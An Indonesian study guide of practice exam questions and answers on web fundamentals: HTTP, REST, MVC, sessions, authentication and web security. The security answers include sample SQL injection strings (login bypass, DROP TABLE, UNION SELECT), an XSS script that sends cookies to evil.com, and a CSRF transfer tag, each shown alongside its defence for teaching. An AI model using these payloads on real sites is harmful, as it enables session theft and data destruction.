# 📝 Soal Latihan Aktif — Web System and Technology
> **Format:** Konsep + essay singkat — seperti ujian tertulis
> Kerjakan dulu sebelum buka jawaban!

---

## 🔵 Soal 1 — Internet vs Web

**Soal:**
Apa perbedaan antara **Internet** dan **Web**? Berikan minimal 2 contoh layanan internet yang bukan web!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | Internet | Web (World Wide Web) |
|--|---------|---------------------|
| Definisi | Jaringan global yang menghubungkan miliaran perangkat | Salah satu layanan yang berjalan di atas Internet |
| Analogi | Jalan raya | Kendaraan yang berjalan di atas jalan |
| Protokol | TCP/IP | HTTP/HTTPS |

**Layanan Internet yang bukan Web:**
- Email (SMTP, POP3, IMAP)
- FTP (File Transfer Protocol)
- VoIP (Voice over IP) — contoh: WhatsApp Call
- SSH (Remote Server)

**Inti:** Internet = infrastruktur → Web = layanan di atas infrastruktur

</details>

---

## 🔵 Soal 2 — HTTP Request & Response

**Soal:**
Gambarkan alur lengkap ketika user mengetik `https://tokopedia.com/produk` di browser dan menekan Enter. Jelaskan setiap tahapannya!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

```text
1. User ketik URL di browser
         ↓
2. DNS Resolution
   browser → DNS Server → IP 172.217.x.x
         ↓
3. Browser membuat HTTP Request
   GET /produk HTTP/1.1
   Host: tokopedia.com
         ↓
4. TCP Handshake (3-way) + TLS Handshake (HTTPS)
         ↓
5. Request sampai ke Web Server (Nginx/Apache)
         ↓
6. Web Server meneruskan ke aplikasi backend (PHP/Node.js)
         ↓
7. Backend query ke Database (MySQL)
         ↓
8. Backend merespons dengan data
         ↓
9. Web Server mengirim HTTP Response
   HTTP/1.1 200 OK
   Content-Type: text/html
   Body: <html>...</html>
         ↓
10. Browser render HTML + CSS + JavaScript
         ↓
11. Halaman tampil di layar user
```

**Komponen HTTP Request:** Method, URL, Header, Body
**Komponen HTTP Response:** Status Code, Header, Body

</details>

---

## 🔵 Soal 3 — HTTP Methods & Status Code

**Soal:**
Untuk aplikasi e-commerce, tentukan HTTP Method dan Status Code yang tepat untuk setiap operasi berikut:

| Operasi | Method | Status Code Sukses |
|---------|--------|--------------------|
| Tampilkan semua produk | ? | ? |
| Tambah produk baru | ? | ? |
| Edit seluruh data produk ID 5 | ? | ? |
| Edit hanya harga produk ID 5 | ? | ? |
| Hapus produk ID 5 | ? | ? |
| Login gagal (email/password salah) | ? | ? |
| Akses halaman admin tanpa login | ? | ? |

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| Operasi | Method | Status Code | Keterangan |
|---------|--------|-------------|------------|
| Tampilkan semua produk | **GET** | **200 OK** | Berhasil ambil data |
| Tambah produk baru | **POST** | **201 Created** | Resource berhasil dibuat |
| Edit seluruh data produk | **PUT** | **200 OK** | Berhasil update seluruh resource |
| Edit hanya harga | **PATCH** | **200 OK** | Berhasil update sebagian |
| Hapus produk ID 5 | **DELETE** | **204 No Content** | Berhasil hapus, tidak ada body |
| Login gagal | **POST** | **401 Unauthorized** | Belum terautentikasi / kredensial salah |
| Akses admin tanpa login | **GET** | **403 Forbidden** | Tidak punya izin |

**Tambahan penting:**
- 400 = Bad Request (data input tidak valid)
- 404 = Not Found (resource tidak ditemukan)
- 422 = Unprocessable Entity (validasi gagal)
- 500 = Internal Server Error

</details>

---

## 🔵 Soal 4 — Frontend vs Backend

**Soal:**
Bedakan mana yang termasuk **Frontend** dan mana yang **Backend** dari teknologi berikut:

`HTML | PHP | React | MySQL | CSS | Laravel | JavaScript | Node.js | Python | Nginx`

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| Frontend (Client-Side) | Backend (Server-Side) |
|------------------------|----------------------|
| HTML | PHP |
| CSS | Laravel |
| JavaScript | Node.js |
| React | Python |
| | MySQL (Database) |
| | Nginx (Web Server) |

**Frontend** = berjalan di browser, dilihat user
**Backend** = berjalan di server, user tidak bisa lihat langsung

**Catatan:** JavaScript juga bisa jadi Backend (Node.js)!

</details>

---

## 🔵 Soal 5 — Authentication vs Authorization

**Soal:**
Jelaskan perbedaan **Authentication** dan **Authorization** dengan studi kasus sistem kampus (mahasiswa, dosen, admin)!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | Authentication | Authorization |
|--|---------------|---------------|
| Pertanyaan | "Siapa kamu?" | "Apa yang boleh kamu lakukan?" |
| Proses | Verifikasi identitas | Cek hak akses |
| Contoh | Login dengan NIM + Password | Setelah login, tentukan menu yang bisa diakses |

**Studi Kasus Sistem Kampus:**

**Authentication:**
- Mahasiswa login dengan NIM + Password → sistem memverifikasi identitas

**Authorization:**
- Mahasiswa → bisa lihat jadwal, nilai sendiri, input KRS
- Dosen → bisa input nilai, lihat daftar mahasiswanya
- Admin → bisa kelola semua data, tambah/hapus user

```text
Authentication DULU → baru Authorization!
```

</details>

---

## 🔵 Soal 6 — Cookie vs Session

**Soal:**
Jelaskan perbedaan **Cookie** dan **Session**! Dalam kasus apa masing-masing lebih tepat digunakan?

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | Cookie | Session |
|--|--------|---------|
| Disimpan di | **Browser** (client) | **Server** (identifier dikirim ke browser) |
| Keamanan | Lebih rentan (bisa dilihat user) | Lebih aman (data di server) |
| Kapasitas | Terbatas (~4KB) | Lebih besar |
| Durasi | Bisa diatur (expired date) | Biasanya sampai browser ditutup |

**Gunakan Cookie untuk:**
- Preferensi user (tema, bahasa)
- Remember Me (menyimpan token)
- Tracking analytics

**Gunakan Session untuk:**
- Status login
- Data keranjang belanja sementara
- Data yang sensitif (tidak boleh disimpan di browser)

</details>

---

## 🔵 Soal 7 — REST API

**Soal:**
Desain endpoint REST API untuk sistem **manajemen buku perpustakaan** (resource: buku).

Tentukan endpoint lengkap untuk operasi: list semua buku, detail 1 buku, tambah buku, edit buku, hapus buku.

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

```text
GET    /api/buku          → Tampilkan semua buku
POST   /api/buku          → Tambah buku baru
GET    /api/buku/{id}     → Detail buku ID tertentu
PUT    /api/buku/{id}     → Update seluruh data buku
PATCH  /api/buku/{id}     → Update sebagian data buku
DELETE /api/buku/{id}     → Hapus buku
```

**Contoh Response JSON:**

```json
{
    "status": "success",
    "data": {
        "id": 1,
        "judul": "Clean Code",
        "penulis": "Robert C. Martin",
        "tahun": 2008,
        "stok": 3
    }
}
```

**Prinsip REST:**
- Gunakan **noun** (benda), bukan verb: `/buku` bukan `/getBuku`
- Gunakan **HTTP Method** untuk menentukan aksi
- Response dalam format **JSON**

</details>

---

## 🔵 Soal 8 — MVC Architecture

**Soal:**
Dalam arsitektur **MVC**, jelaskan peran masing-masing komponen! Gambarkan alur request dari user sampai response!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| Komponen | Tanggung Jawab |
|----------|---------------|
| **Model** | Kelola data, interaksi database, business logic |
| **View** | Tampilan yang dilihat user (HTML, template) |
| **Controller** | Jembatan antara Model dan View, menerima request, mengatur alur |

**Alur Request MVC:**

```text
User klik tombol "Tampilkan Produk"
         ↓
    CONTROLLER
    (menerima request GET /produk)
         ↓
    MODEL
    (query: SELECT * FROM produk)
         ↓
    DATABASE
    (kembalikan data produk)
         ↓
    CONTROLLER
    (kirim data ke view)
         ↓
    VIEW
    (render HTML tabel produk)
         ↓
    RESPONSE ke browser user
```

**Contoh Framework MVC PHP:** Laravel, CodeIgniter

</details>

---

## 🔵 Soal 9 — CSS Box Model

**Soal:**
Gambarkan dan jelaskan **CSS Box Model**! Sebutkan urutan lapisan dari dalam ke luar!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

```text
┌──────────────────────────┐
│         MARGIN           │  ← Jarak antar elemen (transparan)
│  ┌────────────────────┐  │
│  │      BORDER        │  │  ← Garis tepi elemen
│  │  ┌──────────────┐  │  │
│  │  │   PADDING    │  │  │  ← Jarak konten ke border
│  │  │ ┌──────────┐ │  │  │
│  │  │ │ CONTENT  │ │  │  │  ← Isi elemen (teks, gambar)
│  │  │ └──────────┘ │  │  │
│  │  └──────────────┘  │  │
│  └────────────────────┘  │
└──────────────────────────┘
```

**Urutan dari dalam ke luar:** Content → Padding → Border → Margin

```css
div {
    width: 200px;       /* lebar content */
    padding: 10px;      /* jarak konten ke border */
    border: 2px solid;  /* tebal border */
    margin: 20px;       /* jarak ke elemen lain */
}
```

**box-sizing: border-box** → padding & border masuk ke dalam ukuran width (lebih mudah dihitung)

</details>

---

## 🔵 Soal 10 — Keamanan Web

**Soal:**
Sebutkan dan jelaskan **3 ancaman keamanan web** yang umum! Bagaimana cara mencegah masing-masing?

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| Ancaman | Cara Kerja | Pencegahan |
|---------|------------|-----------|
| **SQL Injection** | Injeksi perintah SQL melalui input form → manipulasi database | Gunakan **Prepared Statement / Parameterized Query**, validasi input |
| **XSS (Cross-Site Scripting)** | Injeksi script JavaScript ke halaman web → mencuri cookie/session | **Escape output** (`htmlspecialchars()`), Content Security Policy (CSP) |
| **CSRF (Cross-Site Request Forgery)** | Memaksa user membuat request tanpa sepengetahuannya | Gunakan **CSRF Token** di setiap form |
| **Brute Force** | Mencoba banyak kombinasi password secara otomatis | Rate limiting, CAPTCHA, Account lockout |
| **Password tidak di-hash** | Password disimpan plaintext → jika database bocor, langsung terbaca | Gunakan `password_hash()` (bcrypt) |

**Contoh SQL Injection:**
```sql
-- Input jahat: ' OR '1'='1
SELECT * FROM users WHERE email = '' OR '1'='1' -- berbahaya!

-- Pencegahan dengan Prepared Statement (PHP PDO):
$stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");
$stmt->execute([$email]);
```

</details>

---

## 🔵 Bonus — Semantic HTML

**Soal:**
Apa manfaat menggunakan **Semantic HTML**? Sebutkan minimal 5 tag semantic HTML dan fungsinya!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**Manfaat Semantic HTML:**
1. Struktur kode lebih jelas dan mudah dibaca
2. Membantu **accessibility** (screen reader)
3. Meningkatkan **SEO** (Search Engine Optimization)
4. Lebih mudah dipelihara (maintainable)

| Tag | Fungsi |
|-----|--------|
| `<header>` | Kepala halaman atau seksi |
| `<nav>` | Menu navigasi |
| `<main>` | Konten utama halaman |
| `<section>` | Seksi/bagian konten yang tematik |
| `<article>` | Konten independen (blog post, berita) |
| `<aside>` | Konten samping (sidebar) |
| `<footer>` | Bagian bawah halaman |
| `<figure>` | Gambar dengan keterangan |

</details>

---

## 📊 Ringkasan Cepat untuk Review

```text
HTTP METHODS:
  GET    = Ambil data (tidak ubah data)
  POST   = Buat data baru
  PUT    = Update seluruh data
  PATCH  = Update sebagian data
  DELETE = Hapus data

STATUS CODE:
  200=OK | 201=Created | 204=No Content
  400=Bad Request | 401=Unauthorized | 403=Forbidden
  404=Not Found | 422=Validation | 500=Server Error

REST API:
  GET /users        → list semua
  POST /users       → buat baru
  GET /users/{id}   → detail
  PUT /users/{id}   → update seluruh
  PATCH /users/{id} → update sebagian
  DELETE /users/{id}→ hapus

MVC:
  Model → data & database
  View  → tampilan (HTML)
  Controller → atur alur request

KEAMANAN:
  SQL Injection → Prepared Statement
  XSS → Escape output, CSP
  CSRF → CSRF Token
  Password → password_hash() (bcrypt)

AUTH:
  Authentication = "Siapa kamu?" (login)
  Authorization  = "Boleh apa kamu?" (hak akses)

Cookie = simpan di browser | Session = data di server
```

---
---

# BAGIAN C — SOAL TEORI & UJIAN LISAN

> Latih kemampuan verbal — jawab keras-keras sebelum buka jawaban!

---

## 💬 T1 — Apa itu Web dan bagaimana cara kerjanya?

**Pertanyaan:** Jelaskan bagaimana web bekerja dari user membuka browser sampai halaman tampil!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**Web** adalah sistem yang memungkinkan akses dan pertukaran dokumen (halaman web) melalui internet menggunakan protokol HTTP/HTTPS.

**Alur kerja web (client-server model):**
```text
1. User ketik URL di browser
         ↓
2. DNS Resolution: domain → IP Address
         ↓
3. TCP Connection (3-way handshake)
   + TLS Handshake (jika HTTPS)
         ↓
4. Browser kirim HTTP Request
   GET /index.html HTTP/1.1
   Host: example.com
         ↓
5. Web Server terima & proses request
   (Nginx/Apache → PHP/Node.js → Database)
         ↓
6. Server kirim HTTP Response
   HTTP/1.1 200 OK
   Content-Type: text/html
         ↓
7. Browser render HTML + CSS + JavaScript
         ↓
8. Halaman tampil di layar user
```

**Komponen utama:**
- **Client** = browser (Chrome, Firefox, Safari)
- **Server** = web server (Nginx, Apache) + backend (PHP, Node.js)
- **Protokol** = HTTP/HTTPS

</details>

---

## 💬 T2 — Apa itu HTTP dan HTTPS? Apa bedanya?

**Pertanyaan:** Jelaskan perbedaan HTTP dan HTTPS! Mengapa HTTPS lebih aman?

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | HTTP | HTTPS |
|--|------|-------|
| Kepanjangan | HyperText Transfer Protocol | HTTP + Secure |
| Port | 80 | 443 |
| Enkripsi | Tidak ada | Ada (SSL/TLS) |
| Keamanan | Data bisa dibaca siapapun | Data terenkripsi — hanya bisa dibaca server & client |
| Ikon browser | 🔓 | 🔒 |

**Mengapa HTTPS lebih aman?**
```text
HTTP:
User → "password: 12345" → Internet (bisa disadap!) → Server

HTTPS:
User → [Enkripsi TLS] → "x7q#k@9$..." → Server → [Dekripsi TLS]
```

**SSL/TLS** memastikan:
- **Confidentiality** — data terenkripsi
- **Integrity** — data tidak bisa diubah di jalan
- **Authentication** — memverifikasi server asli (via SSL Certificate)

</details>

---

## 💬 T3 — Jelaskan semua HTTP Methods!

**Pertanyaan:** Sebutkan HTTP Methods dan jelaskan fungsi serta karakteristik masing-masing!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| Method | Fungsi | Idempotent? | Ada Body? |
|--------|--------|------------|---------|
| **GET** | Mengambil data | Ya | Tidak |
| **POST** | Membuat data baru | Tidak | Ya |
| **PUT** | Update seluruh resource | Ya | Ya |
| **PATCH** | Update sebagian resource | Tidak | Ya |
| **DELETE** | Hapus resource | Ya | Tidak |
| **HEAD** | Seperti GET tapi hanya header | Ya | Tidak |
| **OPTIONS** | Cek method apa yang tersedia | Ya | Tidak |

**Idempotent** = request yang sama diulang berkali-kali menghasilkan hasil yang sama

**Perbedaan POST vs PUT vs PATCH:**
```text
POST   /users        → buat user baru (ID dibuat server)
PUT    /users/1      → ganti SELURUH data user ID 1
PATCH  /users/1      → ubah SEBAGIAN data user ID 1 (misal: hanya email)
```

</details>

---

## 💬 T4 — Jelaskan HTTP Status Code yang penting!

**Pertanyaan:** Sebutkan status code HTTP dan kelompokkan berdasarkan kategorinya!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| Kelompok | Arti | Contoh |
|---------|------|--------|
| **1xx** | Informational | 100 Continue |
| **2xx** | Sukses | 200 OK, 201 Created, 204 No Content |
| **3xx** | Redirect | 301 Moved Permanently, 302 Found |
| **4xx** | Client Error | 400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found |
| **5xx** | Server Error | 500 Internal Server Error, 503 Service Unavailable |

**Yang paling penting hafal:**

| Code | Nama | Kapan terjadi |
|------|------|--------------|
| **200** | OK | Request berhasil |
| **201** | Created | Resource berhasil dibuat (POST) |
| **204** | No Content | Berhasil tapi tidak ada response body (DELETE) |
| **400** | Bad Request | Data request tidak valid |
| **401** | Unauthorized | Belum login / token expired |
| **403** | Forbidden | Sudah login tapi tidak punya akses |
| **404** | Not Found | Resource tidak ditemukan |
| **422** | Unprocessable Entity | Validasi input gagal |
| **500** | Internal Server Error | Error di sisi server |

**Hafalan:** 2xx=sukses, 4xx=salah client, 5xx=salah server

</details>

---

## 💬 T5 — Apa perbedaan GET dan POST?

**Pertanyaan:** Jelaskan perbedaan GET dan POST dari sisi keamanan dan penggunaan!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | GET | POST |
|--|-----|------|
| Data dikirim via | URL (query string) | HTTP Body |
| Terlihat di URL? | Ya — `?nama=Budi&pass=123` | Tidak |
| Tersimpan di history? | Ya | Tidak |
| Bisa di-bookmark? | Ya | Tidak |
| Ukuran data | Terbatas (~2000 karakter) | Tidak terbatas |
| Cache | Ya, bisa di-cache | Tidak |
| Contoh penggunaan | Filter produk, pencarian | Login, submit form, upload file |

**Penting:** POST lebih aman untuk data sensitif karena tidak terlihat di URL, **tapi bukan berarti otomatis aman** — tetap perlu HTTPS dan validasi server.

**Contoh GET:**
```
GET /produk?kategori=elektronik&harga_max=1000000
```

**Contoh POST body:**
```json
{
    "email": "user@mail.com",
    "password": "rahasia123"
}
```

</details>

---

## 💬 T6 — Apa itu REST API?

**Pertanyaan:** Jelaskan apa itu REST API, prinsip-prinsipnya, dan bagaimana format endpoint yang benar!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**REST (Representational State Transfer)** adalah gaya arsitektur untuk membuat API menggunakan protokol HTTP dengan standar yang konsisten.

**Prinsip REST:**
1. **Stateless** — setiap request harus mengandung semua informasi yang dibutuhkan (server tidak menyimpan state client)
2. **Client-Server** — client dan server terpisah
3. **Uniform Interface** — format endpoint konsisten
4. **Resource-based** — URL merepresentasikan resource/benda, bukan aksi

**Format Endpoint yang Benar:**
```text
✅ BENAR (noun):
GET    /produk
POST   /produk
GET    /produk/{id}
PUT    /produk/{id}
DELETE /produk/{id}

❌ SALAH (verb):
GET    /getProduk
POST   /createProduk
GET    /getDetailProduk/1
POST   /deleteProduk
```

**Contoh lengkap untuk resource `buku`:**
```text
GET    /api/buku          → List semua buku
POST   /api/buku          → Tambah buku baru
GET    /api/buku/{id}     → Detail buku
PUT    /api/buku/{id}     → Update seluruh data buku
PATCH  /api/buku/{id}     → Update sebagian data buku
DELETE /api/buku/{id}     → Hapus buku
```

</details>

---

## 💬 T7 — Apa itu MVC?

**Pertanyaan:** Jelaskan pola arsitektur MVC! Apa tanggung jawab setiap komponen?

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**MVC (Model-View-Controller)** adalah pola arsitektur yang memisahkan aplikasi menjadi tiga komponen utama untuk meningkatkan keteraturan dan kemudahan pemeliharaan.

| Komponen | Tanggung Jawab | Teknologi |
|----------|---------------|-----------|
| **Model** | Data, database, business logic | PHP + MySQL |
| **View** | Tampilan yang dilihat user | HTML, CSS, Template |
| **Controller** | Jembatan Model-View, atur alur request | PHP Class/Function |

**Alur MVC:**
```text
Browser request GET /produk
        ↓
CONTROLLER (ProdukController)
→ Terima request
→ Panggil Model
        ↓
MODEL (Produk)
→ Query: SELECT * FROM produk
→ Return data array
        ↓
CONTROLLER
→ Kirim data ke View
        ↓
VIEW (produk/index.php)
→ Render HTML tabel produk
        ↓
Response HTML ke browser
```

**Manfaat MVC:**
- Separation of Concerns — setiap bagian punya tanggung jawab jelas
- Mudah ditest dan di-maintain
- Tim bisa bekerja paralel (frontend & backend)

**Contoh Framework MVC:** Laravel (PHP), CodeIgniter (PHP), Django (Python), Express (Node.js)

</details>

---

## 💬 T8 — Apa perbedaan Cookie dan Session?

**Pertanyaan:** Jelaskan perbedaan Cookie dan Session! Kapan menggunakan masing-masing?

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | Cookie | Session |
|--|--------|---------|
| Disimpan di | **Browser (client)** | **Server** (hanya ID session di browser) |
| Keamanan | Lebih rentan (user bisa baca/edit) | Lebih aman (data di server) |
| Kapasitas | ~4KB | Lebih besar |
| Masa hidup | Bisa diatur (expired date) | Sampai browser ditutup / timeout |
| Contoh penggunaan | Remember me, preferensi, theme | Status login, keranjang belanja |

**Alur Session:**
```text
1. User login
2. Server buat session → simpan data di server
3. Server kirim session_id ke browser (via cookie)
4. Browser simpan session_id
5. Request berikutnya → browser kirim session_id
6. Server ambil data session berdasarkan session_id
```

**PHP:**
```php
// Simpan session
session_start();
$_SESSION['user_id'] = 10;

// Simpan cookie
setcookie('tema', 'dark', time() + 86400); // expired 1 hari
```

</details>

---

## 💬 T9 — Apa itu Authentication dan Authorization?

**Pertanyaan:** Jelaskan perbedaan Authentication dan Authorization! Berikan contoh konkret!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | Authentication | Authorization |
|--|---------------|---------------|
| Pertanyaan | **"Siapa kamu?"** | **"Apa yang boleh kamu lakukan?"** |
| Proses | Verifikasi identitas | Cek hak akses |
| Urutan | **Pertama** | **Setelah** authentication |
| Contoh | Login dengan email + password | Admin bisa hapus user, user biasa tidak bisa |

**Flow lengkap:**
```text
1. User input email + password
         ↓
2. Server verifikasi (AUTHENTICATION)
   → email ada di database? password cocok?
   → Jika ya → buat session/token
         ↓
3. User akses halaman admin (AUTHORIZATION)
   → Cek: apakah role user = 'admin'?
   → Jika ya → tampilkan halaman admin
   → Jika tidak → 403 Forbidden
```

**Jawaban singkat:**
> "Authentication adalah proses memverifikasi identitas user — 'siapa kamu?' seperti proses login. Authorization adalah proses menentukan apa yang boleh dilakukan user setelah berhasil login — 'apa hakmu?' seperti mengecek apakah user adalah admin."

</details>

---

## 💬 T10 — Apa itu SQL Injection dan bagaimana mencegahnya?

**Pertanyaan:** Jelaskan cara kerja SQL Injection dan cara pencegahannya!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**SQL Injection** adalah serangan di mana attacker menyisipkan perintah SQL berbahaya melalui input user untuk memanipulasi database.

**Cara kerja:**
```php
// KODE BERBAHAYA — rentan SQL Injection
$email = $_POST['email'];  // attacker input: ' OR '1'='1
$query = "SELECT * FROM users WHERE email = '$email'";
// Query jadi: SELECT * FROM users WHERE email = '' OR '1'='1'
// '1'='1' selalu true → semua user tampil!
```

**Skenario serangan:**
- Login bypass: input `' OR '1'='1`
- Hapus data: input `'; DROP TABLE users; --`
- Ambil semua data: input `' UNION SELECT * FROM users --`

**Pencegahan — Prepared Statement (PDO):**
```php
// AMAN — Prepared Statement
$stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");
$stmt->execute([$email]);

// Atau dengan named parameter
$stmt = $pdo->prepare("SELECT * FROM users WHERE email = :email");
$stmt->execute([':email' => $email]);
```

**Pencegahan lainnya:**
- Validasi dan sanitasi input
- Principle of least privilege (DB user hanya punya hak yang diperlukan)
- Web Application Firewall (WAF)

</details>

---

## 💬 T11 — Apa itu XSS dan CSRF?

**Pertanyaan:** Jelaskan serangan XSS dan CSRF beserta cara pencegahannya!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**XSS (Cross-Site Scripting):**
- Attacker menyisipkan script JavaScript ke halaman web
- Script berjalan di browser korban

```html
<!-- Attacker input di kolom komentar: -->
<script>document.location='https://evil.com?c='+document.cookie</script>

<!-- Jika tidak di-escape, script berjalan dan mencuri cookie user! -->
```

**Pencegahan XSS:**
```php
// Escape output sebelum tampilkan ke HTML
echo htmlspecialchars($input, ENT_QUOTES, 'UTF-8');

// Atau di Blade Laravel: {{ $variable }} otomatis di-escape
```

---

**CSRF (Cross-Site Request Forgery):**
- Attacker memaksa user yang sudah login untuk melakukan aksi tanpa sepengetahuannya

```html
<!-- Halaman jahat yang dikunjungi user -->
<img src="https://bank.com/transfer?to=attacker&jumlah=1000000">
<!-- Browser kirim request ke bank.com dengan cookie user! -->
```

**Pencegahan CSRF:**
```php
// Generate CSRF Token unik di setiap form
<form method="POST">
    <input type="hidden" name="_token" value="<?= csrf_token() ?>">
    ...
</form>

// Server verifikasi token saat request masuk
```

| Serangan | Target | Pencegahan |
|---------|--------|-----------|
| XSS | Injeksi script ke browser korban | Escape output, CSP header |
| CSRF | Paksa aksi lewat request palsu | CSRF Token, SameSite Cookie |

</details>

---

## 💬 T12 — Apa itu JSON? Mengapa digunakan di API?

**Pertanyaan:** Jelaskan apa itu JSON, struktur datanya, dan mengapa banyak digunakan di REST API!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**JSON (JavaScript Object Notation)** adalah format pertukaran data yang ringan dan mudah dibaca manusia maupun mesin.

**Struktur data JSON:**
```json
{
    "id": 1,
    "nama": "Fauzan",
    "aktif": true,
    "nilai": null,
    "hobi": ["coding", "gaming", "membaca"],
    "alamat": {
        "kota": "Jakarta",
        "kodepos": "12345"
    }
}
```

**Tipe data dalam JSON:**
- `string` → `"teks"`
- `number` → `42`, `3.14`
- `boolean` → `true`, `false`
- `null` → `null`
- `array` → `["a", "b", "c"]`
- `object` → `{"key": "value"}`

**Mengapa JSON populer di API:**
- Ringan dan efisien (lebih kecil dari XML)
- Mudah dibaca manusia
- Native di JavaScript
- Didukung semua bahasa pemrograman modern
- Mudah di-parse dan di-generate

**PHP:**
```php
// PHP array → JSON string
$data = ['nama' => 'Fauzan', 'umur' => 22];
echo json_encode($data);     // {"nama":"Fauzan","umur":22}

// JSON string → PHP array
$json = '{"nama":"Fauzan"}';
$array = json_decode($json, true);
echo $array['nama'];  // Fauzan
```

</details>

---

## 💬 T13 — Apa itu Responsive Web Design?

**Pertanyaan:** Jelaskan apa itu Responsive Web Design dan teknik-teknik yang digunakan!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**Responsive Web Design** adalah pendekatan desain web agar tampilan menyesuaikan secara otomatis dengan berbagai ukuran layar (desktop, tablet, mobile).

**Kenapa penting?**
- Lebih dari 60% traffic web berasal dari mobile
- Google menggunakan mobile-first indexing untuk SEO
- User experience yang baik di semua perangkat

**Teknik Responsive:**

| Teknik | Penjelasan |
|--------|-----------|
| **CSS Media Query** | Aturan CSS berbeda berdasarkan lebar layar |
| **Flexbox** | Layout satu dimensi yang fleksibel |
| **CSS Grid** | Layout dua dimensi yang powerful |
| **Relative Units** | `%`, `vw`, `vh`, `em`, `rem` — bukan pixel tetap |
| **Viewport Meta Tag** | Memberitahu browser untuk menyesuaikan skala |

```html
<!-- Wajib ada di HTML untuk responsive -->
<meta name="viewport" content="width=device-width, initial-scale=1.0">
```

```css
/* Mobile First: mulai dari layar kecil */
.container { width: 100%; }

/* Tablet ke atas */
@media (min-width: 768px) {
    .container { width: 750px; }
}

/* Desktop */
@media (min-width: 1024px) {
    .container { width: 960px; }
}
```

</details>

---

## 💬 T14 — Apa itu Framework? Apa bedanya dengan Library?

**Pertanyaan:** Jelaskan perbedaan Framework dan Library! Sebutkan contohnya!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

| | Framework | Library |
|--|-----------|---------|
| Definisi | Kerangka kerja lengkap dengan struktur aplikasi | Kumpulan fungsi yang bisa dipanggil |
| Kontrol | Framework yang **mengontrol alur** program (Inversion of Control) | Kamu yang mengontrol, kapan dan di mana memanggil |
| Fleksibilitas | Lebih mengikuti aturan framework | Bebas digunakan di mana saja |
| Analogi | Rumah yang sudah jadi (tinggal isi) | Batu bata (kamu yang membangun) |

**Contoh Framework:**
- PHP: Laravel, CodeIgniter, Symfony
- JavaScript: React, Vue, Angular, Next.js
- Python: Django, Flask, FastAPI

**Contoh Library:**
- JavaScript: jQuery, Lodash, Axios, Moment.js
- PHP: PHPMailer, Guzzle HTTP

**Jawaban singkat:**
> "Framework adalah kerangka kerja yang sudah menyediakan struktur aplikasi — kita mengikuti aturannya. Library adalah koleksi fungsi yang kita panggil sesuai kebutuhan — kita yang mengontrol. Framework = rumah siap pakai, Library = material bangunan."

</details>

---

## 💬 T15 — Apa itu Client-Side vs Server-Side Rendering?

**Pertanyaan:** Jelaskan perbedaan Client-Side Rendering (CSR) dan Server-Side Rendering (SSR)!

<details>
<summary>💡 Klik untuk lihat jawaban</summary>

**Server-Side Rendering (SSR):**
- HTML di-generate di **server** sebelum dikirim ke browser
- Browser langsung terima HTML yang sudah jadi

```text
Browser → Request → Server → Generate HTML → Kirim HTML lengkap → Browser render
```

**Client-Side Rendering (CSR):**
- Server mengirim HTML kosong + JavaScript
- **Browser** yang men-generate HTML menggunakan JavaScript

```text
Browser → Request → Server → Kirim HTML kosong + JS → Browser jalankan JS → Tampil
```

**Perbandingan:**

| | SSR | CSR |
|--|-----|-----|
| Kecepatan tampil pertama | Lebih cepat (first paint) | Lebih lambat |
| SEO | Lebih baik (HTML sudah ada) | Lebih sulit (bot sulit baca JS) |
| Interaktivitas | Lebih terbatas | Sangat interaktif (SPA) |
| Load ke server | Lebih berat | Lebih ringan |
| Contoh teknologi | PHP (Laravel), Next.js SSR | React, Vue, Angular |

**SPA (Single Page Application)** = aplikasi web yang menggunakan CSR — halaman tidak reload tapi konten berubah dinamis melalui JavaScript (React, Vue, Angular).

</details>

---

## 🎤 Tips Ujian Lisan Web System & Technology

```text
STRUKTUR JAWABAN YANG BAIK:
  1. Definisi + kepanjangan
  2. Cara kerja / flow
  3. Contoh konkret
  4. Perbedaan dengan konsep serupa

KATA KUNCI WAJIB DISEBUT:
  HTTP:
  → HTTP=80 (tidak terenkripsi) | HTTPS=443 (SSL/TLS)
  → GET=ambil | POST=buat | PUT=update semua | PATCH=update sebagian | DELETE=hapus
  → 2xx=sukses | 4xx=client error | 5xx=server error
  → 200=OK | 201=Created | 401=Unauthorized | 403=Forbidden | 404=Not Found

  REST API:
  → Stateless, resource-based, gunakan noun bukan verb
  → Format: GET/POST/PUT/PATCH/DELETE /resource/{id}
  → Response dalam JSON

  MVC:
  → Model = data & database
  → View = tampilan (HTML)
  → Controller = jembatan, atur alur request

  KEAMANAN:
  → SQL Injection → Prepared Statement
  → XSS → escape output (htmlspecialchars)
  → CSRF → CSRF Token di setiap form
  → Password → hash dulu (password_hash + bcrypt)

  AUTH:
  → Authentication = "Siapa kamu?" (login dulu)
  → Authorization = "Boleh apa?" (cek hak akses, SETELAH auth)
  → Cookie = di browser | Session = di server

  JSON:
  → Format ringan key-value
  → json_encode() PHP→JSON | json_decode() JSON→PHP
```
